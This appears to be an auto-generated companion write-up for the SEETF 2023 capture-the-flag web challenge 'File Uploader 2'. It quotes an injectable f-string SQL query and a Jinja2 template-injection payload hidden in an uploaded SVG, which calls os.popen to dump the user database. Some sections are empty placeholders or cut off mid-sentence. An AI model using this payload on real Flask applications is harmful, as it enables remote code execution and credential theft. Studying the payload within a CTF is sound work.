# File Uploader 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-77DF0895C85A96DE`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/web/file-uploader-2/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/file-uploader-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

Well, the devs updated the file uploading website to include a login page. Can you find the password? (flag is the password)

## Concept

Well, the devs updated the file uploading website to include a login page. Can you find the password? (flag is the password)

## Objective

Reproduce the documented solution for File Uploader 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1:
- Step 2:
- Step 3:

## Tools

python, file, docker

## Phases

### analysis: Step 1:

Login with the credentials username:dXNlcm5hbWVpbmJhc2U2NA and password:<REDACTED_SECRET> This works because

Documented artifact:
query = f'SELECT * FROM users WHERE dXNlcm5hbWVpbmJhc2U2NA = "{username}" AND cGFzc3dvcmRpbmJhc2U2NA = "{password}";'

### analysis: Step 2:

Upload a file sol.svg with the following lines within:

Documented artifact:

{{ self.__init__.__globals__.__builtins__.__import__('os').popen("python -c 'import sqlite3;con = "+'sqlite3.connect("user.db");cur = con.cursor();print(cur.execute("SELECT * FROM users").fetchone())'+"'").read() }}

### analysis: Step 3:

Access the uploaded file's url for the flag. This works because of the viewfile function:

```text
def viewfile(path):
    if session['filename'] == path:
        try:
            return render_template('static'+'/'+path)
        except:
            return send_from_directory(UPLOAD_FOLDER, path)
```

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/web/file-uploader-2/README.md`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/file-uploader-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
